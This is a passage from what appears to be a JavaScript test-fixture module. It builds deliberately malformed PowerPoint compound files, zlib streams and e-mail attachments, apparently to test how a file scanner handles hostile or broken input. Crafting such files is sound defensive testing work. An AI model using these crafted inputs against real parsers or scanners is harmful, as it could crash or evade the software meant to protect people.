// block fixed or dynamic Huffman), `badHeader` fails at its first byte,
// `magicBad` gives a compound file's magic and then fails.
function pptJunkRecords(kind, n) {
  let z;
  if (kind === 'fixed') z = zlib.deflateSync(Buffer.from('not a compound file'));
  else if (kind === 'dynamic') {
    const t = Buffer.alloc(600); for (let i = 0; i < t.length; i++) t[i] = (i * 7919 + (i >> 3) * 31) & 0xFF;
    z = zlib.deflateSync(t, { level: 9 }).subarray(0, 120);
  } else if (kind === 'badHeader') z = Buffer.from([0x78, 0x9D, 1, 2, 3, 4]);
  else z = cat([zlib.deflateSync(cat([CFB_MAGIC, Buffer.alloc(600)]), { level: 0 }).subarray(0, 24), Buffer.from([0xFF, 0xFF, 0xFF, 0xFF])]);
  const h = Buffer.alloc(4); h.writeUInt32LE(512, 0);
  const one = pptRecord(0, 0x1011, cat([h, z]));
  one.writeUInt16LE(1 << 4, 0);
  return Array(n).fill(one);
}
// A presentation of `records` (PowerPoint Document records), then a
// storage.
const pptThenStorage = (records) => cfb({ 'Current User': Buffer.alloc(32), 'PowerPoint Document': cat(records.concat([pptStorageRecord()])) });
// `junk` compressed ExOleObjStg records that are not compound files, then
// one that is (a storage holding a stream): the walk must count the
// first ones as tried.
function pptJunkThenStorage(junk) {
  const recs = [];
  for (let i = 0; i < junk; i++) recs.push(pptOleStg(Buffer.from('not a compound file ' + i), true));
  const inner = cfb({ 'Ole10Native': Buffer.from('payload') });
  recs.push(pptOleStg(inner, true));
  return cfb({ 'Current User': Buffer.alloc(32), 'PowerPoint Document': cat(recs) });
}
// A text atom, a record whose length runs past the stream, a text atom
// after it. `encrypted`: the Current User stream says the presentation is
// encrypted (its headerToken), so its records are not plain records.
function pptRecordPastStream(encrypted) {
  const doc = cat([pptRecord(0, 0x0FA8, ascii('first')), pptRecord(0, 0x1234, Buffer.alloc(0), 0xFFFFFFFF), pptRecord(0, 0x0FA8, ascii('after'))]);
  const cu = Buffer.alloc(32);
  cu.writeUInt32LE(encrypted ? 0xF3D1C4DF : 0xE391C05F, 12);
  return cfb({ 'Current User': cu, 'PowerPoint Document': doc });
}
// A zlib stream that gives `data`, after `pad` empty stored blocks: 11 +
// 5 × pad + data.length bytes, so its end, and the start of what follows
// it, can be put at any offset.
function zlibPadded(data, pad) {
  const stored = (b, last) => { const h = Buffer.alloc(5); h[0] = last ? 1 : 0; h.writeUInt16LE(b.length, 1); h.writeUInt16LE(b.length ^ 0xFFFF, 3); return cat([h, b]); };
  let a = 1, b = 0;
  for (const x of data) { a = (a + x) % 65521; b = (b + a) % 65521; }
  const ad = Buffer.alloc(4); ad.writeUInt32BE(((b << 16) | a) >>> 0, 0);
  return cat([Buffer.from([0x78, 0x01]), ...Array(pad).fill(stored(Buffer.alloc(0), false)), stored(data, true), ad]);
}
// A compressed ExOleObjStg record whose compound file is written as two
// zlib streams, the first giving its first `head` bytes after `pad` empty
// stored blocks, the second the rest (pako's one call reads on into it).
// `trail`: bytes after the streams.
function pptSplitStorage(inner, head, pad, trail) {
  const h = Buffer.alloc(4); h.writeUInt32LE(inner.length, 0);
  const rec = pptRecord(0, 0x1011, cat([h, zlibPadded(inner.subarray(0, head), pad), zlib.deflateSync(inner.subarray(head)), trail || Buffer.alloc(0)]));
  rec.writeUInt16LE(1 << 4, 0);
  return rec;
}
// A presentation of `records`.
const pptOf = (records) => cfb({ 'Current User': Buffer.alloc(32), 'PowerPoint Document': cat(records) });

// A ZIP and a stored member, an e-mail and an attachment: a hostile file
// carried by another.
function emlAttaching(name, bytes) {
  return Buffer.from(EH + 'MIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary="B"\r\n\r\n--B\r\nContent-Type: text/plain\r\n\r\nsee attached\r\n'
    + `--B\r\nContent-Type: application/octet-stream; name="${name}"\r\nContent-Disposition: attachment; filename="${name}"\r\nContent-Transfer-Encoding: base64\r\n\r\n`
    + bytes.toString('base64').replace(/.{76}/g, '$&\r\n') + '\r\n--B--\r\n', 'latin1');
}

module.exports = {
  regKeys, regText,
  bplist, bpArray, bpDict, bpAscii, bpUtf16, bpInt, bpHead, uintBE,
  bplistArrayLying, bplistArray, bplistSharedRefs, bplistDepth, bplistCycle, bplistSharedString, bplistOverlap, bplistProtoKeys,
  bplistDataKey, bplistLeafKey, bplistLaunchAgent, bplistBadRefs, bplistCutRepeats, bplistEnv, bplistRepeatsThenEnv,
  bplistRepeatCut, bplistLongArgs, bplistArgsThenEnv, bplistUrlTypes,
  emlMimeDepth, emlMimeDepthClean, emlAttachments, emlBigAttachments, emlCapThenProgram, emlAttaching,
  emlParts, emlAtt, tnefNaming, emlEmptyThen, emlBlankPartsThen, emlTextAttsThen, emlNestedLarge,
  zipStored, crc32,
  cfb, pptRecord, pptBackwardsRecord, pptManyNegative, pptManyTexts,
  pptOleStg, pptZlibBomb, pptJunkThenStorage, pptRecordPastStream, pptStorageRecord, pptJunkRecords, pptThenStorage,
  zlibPadded, pptSplitStorage, pptOf, CFB_MAGIC,
};
